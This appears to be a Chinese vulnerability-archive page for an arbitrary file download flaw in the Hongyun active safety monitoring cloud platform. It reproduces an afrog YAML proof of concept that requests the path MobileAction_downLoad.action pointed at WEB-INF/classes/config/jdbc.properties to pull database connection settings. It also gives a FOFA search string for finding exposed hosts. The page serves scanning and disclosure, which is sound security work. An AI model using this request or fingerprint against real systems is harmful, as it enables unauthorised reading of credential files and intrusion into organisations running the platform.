---
title: 'hongyun-808gps-filedownload: 鸿运主动安全监控云平台任意文件下载'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 鸿运主动安全监控云平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-808gps-filedownload.yaml
biupoc_url: https://poc.biu.life/ti/OkyjLP2hWAWzbjQenhSq8IA7OGBkDQfPHaem-LlASvENjlwGeQh2Of5-6drAdzw9A5dehuC7sTvpG7fxcm3a0jY52z-g_QwECyexC2jpVjVbdp9Bt806pDT7HO9n8HCl9Sp1hAtd5zEGlf0
references:
- https://github.com/FeiNiao/Hongyun-Active-Security-Monitoring-Cloud-Platform-for-Any-File-Download
- https://www.ctfiot.com/138802.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/baimao__Ch/article/details/138598087
- https://cn-sec.com/archives/2528108.html
- https://github.com/SleepingBag945/dddd/releases
---

# hongyun-808gps-filedownload: 鸿运主动安全监控云平台任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OkyjLP2hWAWzbjQenhSq8IA7OGBkDQfPHaem-LlASvENjlwGeQh2Of5-6drAdzw9A5dehuC7sTvpG7fxcm3a0jY52z-g_QwECyexC2jpVjVbdp9Bt806pDT7HO9n8HCl9Sp1hAtd5zEGlf0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：鸿运主动安全监控云平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="./open/webApi.html"

## PoC

```yaml
id: hongyun-808gps-filedownload

info:
  name: 鸿运主动安全监控云平台任意文件下载
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: body="./open/webApi.html"
  tags: hongyun,filedownload
  created: 2023/10/18

rules:
  r0:
    request:
      method: GET
      path: /808gps/MobileAction_downLoad.action?path=/WEB-INF/classes/config/jdbc.properties
    expression: response.status == 200 && response.body.bcontains(b'jdbc.connection.driver_class=') && response.body.bcontains(b'jdbc.connection.url=')
expression: r0()
```

独立文件：[`pocs/2025/2025_hongyun-808gps-filedownload-鸿运主动安全监控云平台任意文件下载.yaml`](../../pocs/2025/2025_hongyun-808gps-filedownload-鸿运主动安全监控云平台任意文件下载.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-808gps-filedownload.yaml
- https://github.com/FeiNiao/Hongyun-Active-Security-Monitoring-Cloud-Platform-for-Any-File-Download
- https://www.ctfiot.com/138802.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/baimao__Ch/article/details/138598087
- https://cn-sec.com/archives/2528108.html
- https://github.com/SleepingBag945/dddd/releases
